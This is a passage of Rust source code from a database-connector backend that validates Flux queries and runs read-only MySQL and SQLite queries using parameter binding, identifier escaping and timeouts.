                    if bytes.get(i..i + 4) == Some(b"\"\"\"\"") {
                        flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                        literal_buf.push('"');
                        i += 1;
                        continue;
                    }
                    if bytes.get(i..i + 3) == Some(b"\"\"\"") {
                        flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                        i += 3;
                        closed = true;
                        break;
                    }
                } else if bytes[i] == b'"' {
                    flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                    i += 1;
                    closed = true;
                    break;
                }
                if let Some(c) = src[i..].chars().next() {
                    flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                    literal_buf.push(c);
                    i += c.len_utf8();
                } else {
                    break;
                }
            }
            if !closed {
                return Err(ApiError::Invalid("Flux 字符串引号未闭合"));
            }
            tokens.push(FluxToken::StringLit {
                value: literal_buf,
                has_escape_or_interp,
            });
            can_start_regex = false;
            continue;
        }
        if ch == b'.' {
            tokens.push(FluxToken::Dot);
            i += 1;
            can_start_regex = false;
            continue;
        }
        if ch == b'(' {
            tokens.push(FluxToken::LParen);
            i += 1;
            can_start_regex = true;
            continue;
        }
        if ch == b':' {
            tokens.push(FluxToken::Colon);
            i += 1;
            can_start_regex = true;
            continue;
        }
        if ch == b'=' {
            if matches!(bytes.get(i + 1), Some(b'=' | b'>' | b'~')) {
                tokens.push(FluxToken::Other);
                i += 2;
            } else {
                tokens.push(FluxToken::Eq);
                i += 1;
            }
            can_start_regex = true;
            continue;
        }
        if ch == b'!' && matches!(bytes.get(i + 1), Some(b'=' | b'~')) {
            tokens.push(FluxToken::Other);
            i += 2;
            can_start_regex = true;
            continue;
        }
        if matches!(ch, b'<' | b'>') && bytes.get(i + 1) == Some(&b'=') {
            tokens.push(FluxToken::Other);
            i += 2;
            can_start_regex = true;
            continue;
        }
        if ch == b'|' && bytes.get(i + 1) == Some(&b'>') {
            tokens.push(FluxToken::Other);
            i += 2;
            can_start_regex = true;
            continue;
        }
        if ch.is_ascii_digit() {
            while i < bytes.len() && bytes[i].is_ascii_digit() {
                i += 1;
            }
            tokens.push(FluxToken::Other);
            can_start_regex = false;
            continue;
        }
        if ch.is_ascii_alphabetic() || ch == b'_' {
            let start = i;
            i += 1;
            while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                i += 1;
            }
            let raw_ident = &src[start..i];
            can_start_regex = is_flux_regex_prefix_keyword(raw_ident);
            tokens.push(FluxToken::Ident(raw_ident.to_ascii_lowercase()));
            continue;
        }
        tokens.push(FluxToken::Other);
        if let Some(c) = src[i..].chars().next() {
            i += c.len_utf8();
        } else {
            i += 1;
        }
        can_start_regex = matches!(
            ch,
            b'[' | b'{'
                | b','
                | b'+'
                | b'-'
                | b'*'
                | b'/'
                | b'%'
                | b'<'
                | b'>'
                | b';'
                | b'!'
                | b'&'
                | b'|'
                | b'^'
                | b'?'
        );
    }

    if depth == 0 && tokens.is_empty() {
        return Err(ApiError::Invalid("请输入有效的 Flux 查询语句"));
    }

    validate_flux_tokens(&tokens)?;
    for expr in interpolations {
        validate_flux_fragment(expr, depth + 1)?;
    }
    Ok(())
}

pub(crate) fn validate_readonly_flux(flux: &str) -> Result<(), ApiError> {
    let trimmed = flux.trim();
    if trimmed.is_empty() {
        return Err(ApiError::Invalid("请输入有效的 Flux 查询语句"));
    }
    validate_flux_fragment(trimmed, 0)
}

// =============================================================================
// Execution Dispatcher
// =============================================================================

async fn execute_db_connect(
    cfg: &DataDbConfig,
    req: DbConnectParams,
) -> Result<DbConnectResult, ApiError> {
    let _ = rustls::crypto::ring::default_provider().install_default();
    match req.kind {
        DbKind::Mysql => connect_mysql(cfg, req).await,
        DbKind::Sqlite => connect_sqlite(req).await,
        DbKind::Postgres => connect_postgres(cfg, req).await,
        DbKind::Mssql => connect_mssql(cfg, req).await,
        DbKind::Mongodb => connect_mongodb(cfg, req).await,
        DbKind::Influxdb => connect_influxdb(cfg, req).await,
    }
}

pub(crate) async fn execute_db_query(
    cfg: &DataDbConfig,
    req: DbQueryParams,
) -> Result<(Vec<ParsedTable>, u64, Vec<String>), ApiError> {
    let _ = rustls::crypto::ring::default_provider().install_default();
    let started = Instant::now();
    let (tables, warnings) = match req.conn.kind {
        DbKind::Mysql => query_mysql(cfg, req).await?,
        DbKind::Sqlite => query_sqlite(req).await?,
        DbKind::Postgres => query_postgres(cfg, req).await?,
        DbKind::Mssql => query_mssql(cfg, req).await?,
        DbKind::Mongodb => query_mongodb(cfg, req).await?,
        DbKind::Influxdb => query_influxdb(cfg, req).await?,
    };
    let elapsed_ms = u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX);
    Ok((tables, elapsed_ms, warnings))
}

// =============================================================================
// MySQL Connector (sqlx)
// =============================================================================

fn is_mysql_wire_tx_optional(server_version: &str) -> bool {
    matches!(
        server_version.trim().to_ascii_lowercase().as_str(),
        "starrocks" | "doris"
    )
}

fn mysql_wire_display_label(server_version: &str) -> Option<&'static str> {
    match server_version.trim().to_ascii_lowercase().as_str() {
        "mariadb" => Some("MariaDB"),
        "tidb" => Some("TiDB"),
        "oceanbase" => Some("OceanBase"),
        "starrocks" => Some("StarRocks"),
        "doris" => Some("Doris"),
        "polardb" => Some("PolarDB"),
        _ => None,
    }
}

fn postgres_wire_display_label(server_version: &str) -> Option<&'static str> {
    match server_version.trim().to_ascii_lowercase().as_str() {
        "kingbase" => Some("Kingbase"),
        "gaussdb" => Some("GaussDB"),
        "highgo" => Some("HighGo"),
        _ => None,
    }
}

fn pinned_driver_host(req: &DbConnectParams, addrs: &[SocketAddr]) -> String {
    if !req.ssl
        && let Some(first) = addrs.first()
    {
        return first.ip().to_string();
    }
    req.host.trim().to_owned()
}

fn build_mysql_options_with_host(
    req: &DbConnectParams,
    host: &str,
) -> Result<MySqlConnectOptions, ApiError> {
    if req.password.is_empty() {
        return Err(ApiError::Invalid("请输入密码"));
    }
    let user = if req.username.trim().is_empty() {
        "root"
    } else {
        req.username.trim()
    };
    let charset = match req.charset.trim().to_ascii_lowercase().as_str() {
        "gbk" => "gbk",
        "utf8" => "utf8",
        _ => "utf8mb4",
    };
    let ssl_mode = if req.ssl {
        MySqlSslMode::Required
    } else {
        MySqlSslMode::Disabled
    };
    let mut opts = MySqlConnectOptions::new()
        .host(host)
        .port(req.port)
        .username(user)
        .password(&req.password)
        .charset(charset)
        .ssl_mode(ssl_mode);
    if !req.database.trim().is_empty() {
        opts = opts.database(req.database.trim());
    }
    Ok(opts)
}

async fn connect_mysql(
    cfg: &DataDbConfig,
    req: DbConnectParams,
) -> Result<DbConnectResult, ApiError> {
    let addrs = cfg.validate_and_resolve(&req.host, req.port).await?;
    let driver_host = pinned_driver_host(&req, &addrs);
    let opts = build_mysql_options_with_host(&req, &driver_host)?;

    let mut conn = match tokio::time::timeout(
        DB_CONNECT_TIMEOUT,
        MySqlConnection::connect_with(&opts),
    )
    .await
    {
        Ok(Ok(conn)) => conn,
        Ok(Err(err)) => {
            tracing::warn!(host = %req.host, port = req.port, "MySQL connection failed");
            return Ok(DbConnectResult {
                ok: false,
                message: format!("MySQL 连接失败: {err}"),
                ..Default::default()
            });
        }
        Err(_) => {
            return Ok(DbConnectResult {
                ok: false,
                message: "MySQL 连接超时".to_owned(),
                ..Default::default()
            });
        }
    };

    let dbs_res: Result<Vec<String>, sqlx::Error> = sqlx::query_scalar("SHOW DATABASES")
        .fetch_all(&mut conn)
        .await;
    let databases = match dbs_res {
        Ok(list) => list,
        Err(err) => {
            let _ = conn.close().await;
            return Ok(DbConnectResult {
                ok: false,
                message: format!("获取 MySQL 数据库列表失败: {err}"),
                ..Default::default()
            });
        }
    };

    let mut tables = Vec::new();
    let db_name = req.database.trim();
    if !db_name.is_empty() {
        let tbl_rows_res: Result<Vec<(String, String)>, sqlx::Error> = sqlx::query_as(
            "SELECT TABLE_NAME, TABLE_TYPE FROM information_schema.TABLES WHERE TABLE_SCHEMA = ? ORDER BY TABLE_NAME",
        )
        .bind(db_name)
        .fetch_all(&mut conn)
        .await;
        let tbl_rows = match tbl_rows_res {
            Ok(rows) => rows,
            Err(err) => {
                let _ = conn.close().await;
                return Err(ApiError::BadGateway(format!(
                    "读取 MySQL 数据表列表失败: {err}"
                )));
            }
        };

        for (name, ttype) in tbl_rows {
            let kind = if ttype.eq_ignore_ascii_case("VIEW") {
                "view"
            } else {
                "table"
            };
            tables.push(DbTableInfo {
                name,
                kind: kind.to_owned(),
            });
        }
    }

    let _ = conn.close().await;
    let message = mysql_wire_display_label(&req.server_version).map_or_else(
        || "MySQL 连接成功".to_owned(),
        |label| format!("{label} (MySQL 协议) 连接成功"),
    );
    Ok(DbConnectResult {
        ok: true,
        databases,
        schemas: Vec::new(),
        tables,
        message,
    })
}

async fn query_mysql(
    cfg: &DataDbConfig,
    req: DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let addrs = cfg
        .validate_and_resolve(&req.conn.host, req.conn.port)
        .await?;
    let driver_host = pinned_driver_host(&req.conn, &addrs);
    let opts = build_mysql_options_with_host(&req.conn, &driver_host)?;
    let db_name = req.conn.database.trim().to_owned();

    if req.mode == DbQueryMode::Tables && db_name.is_empty() {
        return Err(ApiError::Invalid("请先选择 MySQL 数据库"));
    }
    if matches!(req.mode, DbQueryMode::Sql | DbQueryMode::Flux) {
        let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Mysql)?;
        validate_readonly_sql(&prepared.sql, SqlDialect::Mysql)?;
    }

    let mut conn = tokio::time::timeout(DB_CONNECT_TIMEOUT, MySqlConnection::connect_with(&opts))
        .await
        .map_err(|_| ApiError::GatewayTimeout("MySQL 连接超时"))?
        .map_err(|err| ApiError::BadGateway(format!("MySQL 连接失败: {err}")))?;

    let result = query_mysql_inner_conn(&mut conn, &db_name, &req).await;
    let _ = conn.close().await;
    result
}

fn sanitize_mysql_sql_mode(mode: &str) -> String {
    mode.split(',')
        .map(str::trim)
        .filter(|tok| {
            !tok.is_empty()
                && !matches!(
                    tok.to_ascii_uppercase().as_str(),
                    "ANSI_QUOTES"
                        | "NO_BACKSLASH_ESCAPES"
                        | "ANSI"
                        | "DB2"
                        | "MAXDB"
                        | "MSSQL"
                        | "MYSQL323"
                        | "MYSQL40"
                        | "ORACLE"
                        | "POSTGRESQL"
                )
        })
        .collect::<Vec<_>>()
        .join(",")
}

#[cfg(test)]
async fn query_mysql_inner(
    pool: &sqlx::MySqlPool,
    db_name: &str,
    req: &DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let mut conn = pool
        .acquire()
        .await
        .map_err(|err| ApiError::BadGateway(format!("获取 MySQL 连接失败: {err}")))?;
    query_mysql_inner_conn(&mut conn, db_name, req).await
}

async fn query_mysql_inner_conn(
    conn: &mut MySqlConnection,
    db_name: &str,
    req: &DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let limit = usize::try_from(req.max_rows).unwrap_or(1000);
    let mut warnings = Vec::new();

    match req.mode {
        DbQueryMode::Tables | DbQueryMode::Collection => {
            if req.selected_tables.is_empty() {
                return Err(ApiError::Invalid("请至少选择一个数据表或视图"));
            }
            let available: HashSet<String> = sqlx::query_scalar(
                "SELECT TABLE_NAME FROM information_schema.TABLES WHERE TABLE_SCHEMA = ?",
            )
            .bind(db_name)
            .fetch_all(&mut *conn)
            .await
            .map_err(|err| ApiError::BadGateway(format!("验证 MySQL 数据表失败: {err}")))?
            .into_iter()
            .collect();

            let mut tables = Vec::with_capacity(req.selected_tables.len());
            let sheet_list = req.selected_tables.clone();
            for tbl in &req.selected_tables {
                if !available.contains(tbl) {
                    return Err(ApiError::InvalidDetail(format!(
                        "MySQL 数据表或视图不存在: {tbl}"
                    )));
                }
                let safe_ident = escape_backtick_ident(tbl);
                let sql = format!("SELECT * FROM `{safe_ident}` LIMIT ?");
                let raw_rows = if is_mysql_wire_tx_optional(&req.conn.server_version) {
                    let tx_rows = match conn.begin().await {
                        Ok(mut tx) => {
                            sqlx::query("SET TRANSACTION READ ONLY")
                                .execute(&mut *tx)
                                .await
                                .ok();
                            let rows = sqlx::query(&sql)
                                .bind(i64::from(req.max_rows))
                                .fetch_all(&mut *tx)
                                .await
                                .map_err(|err| {
                                    ApiError::BadGateway(format!("MySQL 查询表 {tbl} 失败: {err}"))
                                })?;
                            tx.rollback().await.ok();
                            Some(rows)
                        }
                        Err(_) => None,
                    };
                    match tx_rows {
                        Some(rows) => rows,
                        None => sqlx::query(&sql)
                            .bind(i64::from(req.max_rows))
                            .fetch_all(&mut *conn)
                            .await
                            .map_err(|err| {
                                ApiError::BadGateway(format!("MySQL 查询表 {tbl} 失败: {err}"))
                            })?,
                    }
                } else {
                    let mut tx = conn.begin().await.map_err(|err| {
                        ApiError::BadGateway(format!("开启 MySQL 事务失败: {err}"))
                    })?;
                    sqlx::query("SET TRANSACTION READ ONLY")
                        .execute(&mut *tx)
                        .await
                        .ok();
                    let rows = sqlx::query(&sql)
                        .bind(i64::from(req.max_rows))
                        .fetch_all(&mut *tx)
                        .await
                        .map_err(|err| {
                            ApiError::BadGateway(format!("MySQL 查询表 {tbl} 失败: {err}"))
                        })?;
                    tx.rollback().await.ok();
                    rows
                };

                let (mut columns, rows) = decode_mysql_rows(&raw_rows);
                if columns.is_empty() {
                    let schema_cols: Vec<String> = sqlx::query_scalar(
                        "SELECT COLUMN_NAME FROM information_schema.COLUMNS WHERE TABLE_SCHEMA = ? AND TABLE_NAME = ? ORDER BY ORDINAL_POSITION",
                    )
                    .bind(db_name)
                    .bind(tbl)
                    .fetch_all(&mut *conn)
                    .await
                    .unwrap_or_default();
                    if !schema_cols.is_empty() {
                        columns = schema_cols;
                    } else if let Ok(desc) = conn.describe(&sql).await {
                        columns = desc.columns().iter().map(|c| c.name().to_owned()).collect();
                    }
                }
                tables.push(ParsedTable {
                    sheets: Some(sheet_list.clone()),
                    active_sheet: Some(tbl.clone()),
                    table_name: Some(tbl.clone()),
                    columns,
                    rows,
                });
            }
            Ok((tables, warnings))
        }
        DbQueryMode::Sql | DbQueryMode::Flux => {
            let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Mysql)?;
            validate_readonly_sql(&prepared.sql, SqlDialect::Mysql)?;

            let tx_optional = is_mysql_wire_tx_optional(&req.conn.server_version);
            let orig_sql_mode: Option<String> = if tx_optional {
                sqlx::query_scalar("SELECT @@SESSION.sql_mode")
                    .fetch_optional(&mut *conn)
                    .await
                    .ok()
                    .flatten()
            } else {
                sqlx::query_scalar("SELECT @@SESSION.sql_mode")
                    .fetch_optional(&mut *conn)
                    .await
                    .map_err(|err| {
                        ApiError::BadGateway(format!("读取 MySQL 会话 sql_mode 失败: {err}"))
                    })?
            };
            let sanitized_mode = orig_sql_mode.as_deref().map(sanitize_mysql_sql_mode);
            let mode_changed = match (&orig_sql_mode, &sanitized_mode) {
                (Some(orig), Some(sanitized)) => orig != sanitized,
                _ => false,
            };
            if let Some(ref sanitized) = sanitized_mode
                && mode_changed
            {
                sqlx::query("SET SESSION sql_mode = ?")
                    .bind(sanitized)
                    .execute(&mut *conn)
                    .await
                    .map_err(|err| {
                        ApiError::BadGateway(format!("设置 MySQL 会话 sql_mode 失败: {err}"))
                    })?;
            }
            let started_ro_tx = if tx_optional {
                conn.execute("START TRANSACTION READ ONLY").await.is_ok()
            } else {
                if let Err(err) = conn.execute("START TRANSACTION READ ONLY").await {
                    if mode_changed && let Some(ref mode) = orig_sql_mode {
                        let _ = sqlx::query("SET SESSION sql_mode = ?")
                            .bind(mode)
                            .execute(&mut *conn)
                            .await;
                    }
                    return Err(ApiError::BadGateway(format!(
                        "开启 MySQL 只读事务失败: {err}"
                    )));
                }
                true
            };

            let mut q = sqlx::query(&prepared.sql);
            for val in &prepared.bindings {
                q = match val {
                    SqlBindValue::Int(i) => q.bind(*i),
                    SqlBindValue::Float(f) => q.bind(*f),
                    SqlBindValue::Bool(b) => q.bind(*b),
                    SqlBindValue::Text(t) => q.bind(t.as_str()),
                };
            }

            let raw_rows_res =
                tokio::time::timeout(DB_QUERY_TIMEOUT, q.fetch_all(&mut *conn)).await;
            let described_columns: Vec<String> = if matches!(raw_rows_res, Ok(Ok(ref rows)) if rows.is_empty())
            {
                conn.describe(&prepared.sql)
                    .await
                    .map(|desc| desc.columns().iter().map(|c| c.name().to_owned()).collect())
                    .unwrap_or_default()
            } else {
                Vec::new()
            };

            if started_ro_tx {
                conn.execute("ROLLBACK").await.ok();
            }
            if mode_changed && let Some(ref mode) = orig_sql_mode {
                let _ = sqlx::query("SET SESSION sql_mode = ?")
                    .bind(mode)
                    .execute(&mut *conn)
                    .await;
            }

            let mut raw_rows = raw_rows_res
                .map_err(|_| ApiError::GatewayTimeout("MySQL 查询超时"))?
                .map_err(|err| ApiError::InvalidDetail(format!("MySQL SQL 执行失败: {err}")))?;
            if raw_rows.len() > limit {
                raw_rows.truncate(limit);
                warnings.push(format!("结果已截断至最大 {limit} 行"));
            }

            let (mut columns, rows) = decode_mysql_rows(&raw_rows);
            if columns.is_empty() && !described_columns.is_empty() {
                columns = described_columns;
            }
            Ok((
                vec![ParsedTable {
                    sheets: Some(vec!["sql_result".to_owned()]),
                    active_sheet: Some("sql_result".to_owned()),
                    table_name: Some("sql_result".to_owned()),
                    columns,
                    rows,
                }],
                warnings,
            ))
        }
    }
}

fn escape_backtick_ident(ident: &str) -> String {
    ident.replace('`', "``")
}

fn escape_double_quote_ident(ident: &str) -> String {
    ident.replace('"', "\"\"")
}

fn escape_bracket_ident(ident: &str) -> String {
    ident.replace(']', "]]")
}

fn decode_mysql_rows(raw_rows: &[MySqlRow]) -> (Vec<String>, Vec<Value>) {
    let Some(first) = raw_rows.first() else {
        return (Vec::new(), Vec::new());
    };
    let columns: Vec<String> = first
        .columns()
        .iter()
        .map(|c| c.name().to_owned())
        .collect();
    let mut rows = Vec::with_capacity(raw_rows.len());
    for row in raw_rows {
        let mut obj = Map::with_capacity(columns.len());
        for (idx, col) in row.columns().iter().enumerate() {
            let val = decode_mysql_cell(row, idx, col.type_info().name());
            obj.insert(col.name().to_owned(), val);
        }
        rows.push(Value::Object(obj));
    }
    (columns, rows)
}

/// Parses a textual decimal representation (as returned on the wire for MySQL
/// `DECIMAL`/`NUMERIC`/`NEWDECIMAL` or decoded from PostgreSQL binary `NUMERIC`) into a JSON
/// number when representable, falling back to the trimmed decimal string rather than `Value::Null`
/// (`DEF-DATA-21`).
pub(crate) fn parse_decimal_cell_text(raw_text: &str) -> Value {
    let trimmed = raw_text.trim();
    if trimmed.is_empty() {
        return Value::Null;
    }
    if !trimmed.contains('.') && !trimmed.contains('e') && !trimmed.contains('E') {
        if let Ok(i) = trimmed.parse::<i64>() {
            return Value::Number(Number::from(i));
        }
        if let Ok(u) = trimmed.parse::<u64>() {
            return Value::Number(Number::from(u));
        }
    }
    if let Ok(f) = trimmed.parse::<f64>()
        && f.is_finite()
        && let Some(num) = Number::from_f64(f)
    {
        return Value::Number(num);
    }
    Value::String(trimmed.to_owned())
}

fn decode_mysql_cell(row: &MySqlRow, idx: usize, type_name: &str) -> Value {
    if let Ok(raw) = row.try_get_raw(idx)
        && raw.is_null()
    {
        return Value::Null;
    }
    let upper = type_name.to_ascii_uppercase();
    // MySQL sends DECIMAL / NUMERIC / NEWDECIMAL as ASCII decimal bytes on both text and binary
    // wire protocols; `sqlx::MySqlRow::try_get::<String>` rejects `NEWDECIMAL` in `Type::compatible`
    // (DEF-DATA-21), whereas `try_get_unchecked::<&str, _>` invokes `Decode` -> `as_str()` safely.
    if matches!(upper.as_str(), "DECIMAL" | "NUMERIC" | "NEWDECIMAL")
        && let Ok(text) = row.try_get_unchecked::<&str, _>(idx)
    {
        return parse_decimal_cell_text(text);
    }
    if (upper == "BOOLEAN" || upper == "BOOL")
        && let Ok(v) = row.try_get::<bool, _>(idx)
    {
        return Value::Bool(v);
    }
    if upper.contains("UNSIGNED")
        && let Ok(v) = row.try_get::<u64, _>(idx)
    {
        return Value::Number(Number::from(v));
    }
    if matches!(
        upper.as_str(),
        "TINYINT" | "SMALLINT" | "MEDIUMINT" | "INT" | "INTEGER" | "BIGINT" | "YEAR"
    ) && let Ok(v) = row.try_get::<i64, _>(idx)
    {
        return Value::Number(Number::from(v));
    }
    if matches!(upper.as_str(), "FLOAT" | "DOUBLE")
        && let Ok(v) = row.try_get::<f64, _>(idx)
    {
        return Number::from_f64(v).map_or(Value::Null, Value::Number);
    }
    if upper == "JSON"
        && let Ok(s) = row.try_get::<String, _>(idx)
    {
        return serde_json::from_str::<Value>(&s).unwrap_or(Value::String(s));
    }
    if upper == "DATE"
        && let Ok(v) = row.try_get::<chrono::NaiveDate, _>(idx)
    {
        return Value::String(v.to_string());
    }
    if (upper == "DATETIME" || upper == "TIMESTAMP")
        && let Ok(v) = row.try_get::<chrono::NaiveDateTime, _>(idx)
    {
        return Value::String(v.format("%Y-%m-%d %H:%M:%S").to_string());
    }
    if upper == "TIME"
        && let Ok(v) = row.try_get::<chrono::NaiveTime, _>(idx)
    {
        return Value::String(v.to_string());
    }
    if let Ok(s) = row.try_get::<String, _>(idx) {
        if matches!(upper.as_str(), "DECIMAL" | "NUMERIC" | "NEWDECIMAL") {
            return parse_decimal_cell_text(&s);
        }
        return Value::String(s);
    }
    if let Ok(v) = row.try_get::<i64, _>(idx) {
        return Value::Number(Number::from(v));
    }
    if let Ok(v) = row.try_get::<f64, _>(idx) {
        return Number::from_f64(v).map_or(Value::Null, Value::Number);
    }
    if let Ok(bytes) = row.try_get::<Vec<u8>, _>(idx) {
        if let Ok(text) = std::str::from_utf8(&bytes) {
            return Value::String(text.to_owned());
        }
        return Value::String(BASE64_STANDARD.encode(&bytes));
    }
    if let Ok(bytes) = row.try_get_unchecked::<&[u8], _>(idx) {
        if let Ok(text) = std::str::from_utf8(bytes) {
            return Value::String(text.to_owned());
        }
        return Value::String(BASE64_STANDARD.encode(bytes));
    }
    Value::Null
}

// =============================================================================
// SQLite Connector (sqlx)
// =============================================================================

struct TempSqliteFile {
    path: PathBuf,
}

impl TempSqliteFile {
    async fn create(bytes: &[u8]) -> Result<Self, ApiError> {
        if bytes.is_empty() {
            return Err(ApiError::Invalid("请上传 SQLite .db 数据库文件"));
        }
        if bytes.len() > MAX_SQLITE_BYTES {
            return Err(ApiError::Invalid("SQLite 数据库文件大小超过 10 MB 限制"));
        }
        if bytes.len() < SQLITE_MAGIC.len() || &bytes[..SQLITE_MAGIC.len()] != SQLITE_MAGIC {
            return Err(ApiError::Invalid(
                "无效的 SQLite 数据库文件（缺少 SQLite format 3 文件头）",
            ));
        }
        let path = std::env::temp_dir().join(format!("digitaltwin_sqlite_{}.db", Uuid::new_v4()));
        tokio::fs::write(&path, bytes)
            .await
            .map_err(|err| ApiError::InvalidDetail(format!("写入临时 SQLite 文件失败: {err}")))?;
        Ok(Self { path })
    }

    async fn cleanup(self) {
        let path = self.path.clone();
        std::mem::forget(self);
        let _ = tokio::fs::remove_file(path).await;
    }
}

impl Drop for TempSqliteFile {
    fn drop(&mut self) {
        let _ = std::fs::remove_file(&self.path);
    }
}

async fn connect_sqlite(req: DbConnectParams) -> Result<DbConnectResult, ApiError> {
    let temp = TempSqliteFile::create(&req.sqlite_bytes).await?;
    let opts = SqliteConnectOptions::new()
        .filename(&temp.path)
        .read_only(true)
        .create_if_missing(false);

    let pool = match SqlitePoolOptions::new()
        .max_connections(1)
        .connect_with(opts)
        .await
    {
        Ok(pool) => pool,
        Err(err) => {
            temp.cleanup().await;
            return Ok(DbConnectResult {
                ok: false,
                message: format!("打开 SQLite 文件失败: {err}"),
                ..Default::default()
            });
        }
    };

    let rows_res: Result<Vec<(String, String)>, sqlx::Error> = sqlx::query_as(
        "SELECT name, type FROM sqlite_master WHERE type IN ('table', 'view') AND name NOT LIKE 'sqlite_%' ORDER BY name",
    )
    .fetch_all(&pool)
    .await;

    pool.close().await;
    temp.cleanup().await;

    match rows_res {
        Ok(rows) => {
            let tables = rows
                .into_iter()
                .map(|(name, kind)| DbTableInfo { name, kind })
                .collect();
            Ok(DbConnectResult {
                ok: true,
                databases: vec!["main".to_owned()],
                schemas: Vec::new(),
                tables,
                message: "SQLite 文件解析成功".to_owned(),
            })
        }
        Err(err) => Ok(DbConnectResult {
            ok: false,
            message: format!("读取 SQLite 数据表失败: {err}"),
            ..Default::default()
        }),
    }
}

async fn query_sqlite(req: DbQueryParams) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let temp = TempSqliteFile::create(&req.conn.sqlite_bytes).await?;
    let opts = SqliteConnectOptions::new()
        .filename(&temp.path)
        .read_only(true)
        .create_if_missing(false);

    let pool = SqlitePoolOptions::new()
        .max_connections(1)
        .connect_with(opts)
        .await
        .map_err(|err| ApiError::InvalidDetail(format!("打开 SQLite 文件失败: {err}")))?;

    let result = query_sqlite_inner(&pool, &req).await;
    pool.close().await;
    temp.cleanup().await;
    result
}

async fn query_sqlite_inner(
    pool: &sqlx::SqlitePool,
    req: &DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let limit = usize::try_from(req.max_rows).unwrap_or(1000);
    let mut warnings = Vec::new();

    match req.mode {
        DbQueryMode::Tables | DbQueryMode::Collection => {
            let all_tables: Vec<String> = sqlx::query_scalar(
                "SELECT name FROM sqlite_master WHERE type IN ('table', 'view') AND name NOT LIKE 'sqlite_%' ORDER BY name",
            )
            .fetch_all(pool)
            .await
            .map_err(|err| ApiError::InvalidDetail(format!("读取 SQLite 表列表失败: {err}")))?;

            let target_tables: Vec<String> = if req.selected_tables.is_empty() {
                all_tables.clone()
            } else {
                let valid_set: HashSet<&str> = all_tables.iter().map(String::as_str).collect();
                for selected in &req.selected_tables {
                    if !valid_set.contains(selected.as_str()) {
                        return Err(ApiError::InvalidDetail(format!(
                            "SQLite 数据表或视图不存在: {selected}"
                        )));
                    }
                }
                req.selected_tables.clone()
            };

            let mut tables = Vec::with_capacity(target_tables.len());
            for tbl in &target_tables {
                let safe_ident = escape_double_quote_ident(tbl);
                let sql = format!("SELECT * FROM \"{safe_ident}\" LIMIT ?");
                let raw_rows = sqlx::query(&sql)
                    .bind(i64::from(req.max_rows))
                    .fetch_all(pool)
                    .await
                    .map_err(|err| {
                        ApiError::InvalidDetail(format!("查询 SQLite 表 {tbl} 失败: {err}"))
                    })?;
                let (mut columns, rows) = decode_sqlite_rows(&raw_rows);
                if columns.is_empty() {
                    let pragma_sql = format!("PRAGMA table_info(\"{safe_ident}\")");
                    let pragma_cols: Vec<String> = sqlx::query(&pragma_sql)
                        .fetch_all(pool)
                        .await
                        .map(|meta_rows| {
                            meta_rows
                                .into_iter()
                                .filter_map(|r| r.try_get::<String, _>("name").ok())
                                .collect()
                        })
                        .unwrap_or_default();
                    if !pragma_cols.is_empty() {
                        columns = pragma_cols;
                    } else if let Ok(desc) = pool.describe(&sql).await {
                        columns = desc.columns().iter().map(|c| c.name().to_owned()).collect();
                    }
                }
                tables.push(ParsedTable {
                    sheets: Some(target_tables.clone()),
                    active_sheet: Some(tbl.clone()),
                    table_name: Some(tbl.clone()),
                    columns,
                    rows,
                });
            }
            Ok((tables, warnings))
        }
        DbQueryMode::Sql | DbQueryMode::Flux => {
            let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::Sqlite)?;
            validate_readonly_sql(&prepared.sql, SqlDialect::Sqlite)?;

            let mut q = sqlx::query(&prepared.sql);
            for val in &prepared.bindings {
                q = match val {
                    SqlBindValue::Int(i) => q.bind(*i),
                    SqlBindValue::Float(f) => q.bind(*f),
                    SqlBindValue::Bool(b) => q.bind(*b),
                    SqlBindValue::Text(t) => q.bind(t.as_str()),
                };
            }

            let mut raw_rows = tokio::time::timeout(DB_QUERY_TIMEOUT, q.fetch_all(pool))
                .await
                .map_err(|_| ApiError::GatewayTimeout("SQLite 查询超时"))?
                .map_err(|err| ApiError::InvalidDetail(format!("SQLite SQL 执行失败: {err}")))?;
            if raw_rows.len() > limit {
                raw_rows.truncate(limit);
                warnings.push(format!("结果已截断至最大 {limit} 行"));
            }

            let (mut columns, rows) = decode_sqlite_rows(&raw_rows);
            if columns.is_empty()
                && let Ok(desc) = pool.describe(&prepared.sql).await
            {
                columns = desc.columns().iter().map(|c| c.name().to_owned()).collect();
            }
            Ok((
                vec![ParsedTable {
                    sheets: Some(vec!["sql_result".to_owned()]),
                    active_sheet: Some("sql_result".to_owned()),
                    table_name: Some("sql_result".to_owned()),
                    columns,
                    rows,
                }],
                warnings,
            ))
        }
    }
}

fn decode_sqlite_rows(raw_rows: &[SqliteRow]) -> (Vec<String>, Vec<Value>) {
    let Some(first) = raw_rows.first() else {
        return (Vec::new(), Vec::new());
    };
    let columns: Vec<String> = first
        .columns()
        .iter()
        .map(|c| c.name().to_owned())
        .collect();
    let mut rows = Vec::with_capacity(raw_rows.len());
    for row in raw_rows {
        let mut obj = Map::with_capacity(columns.len());
        for (idx, col) in row.columns().iter().enumerate() {
            let val = decode_sqlite_cell(row, idx, col.type_info().name());
            obj.insert(col.name().to_owned(), val);
        }
        rows.push(Value::Object(obj));
    }
    (columns, rows)
}

fn decode_sqlite_cell(row: &SqliteRow, idx: usize, type_name: &str) -> Value {
    if let Ok(raw) = row.try_get_raw(idx)
        && raw.is_null()
    {
        return Value::Null;
    }
    let upper = type_name.to_ascii_uppercase();
    if upper == "BOOLEAN"
        && let Ok(v) = row.try_get::<bool, _>(idx)
    {
        return Value::Bool(v);
    }
    if upper == "INTEGER"
        && let Ok(v) = row.try_get::<i64, _>(idx)
    {
        return Value::Number(Number::from(v));
    }
    if upper == "REAL"
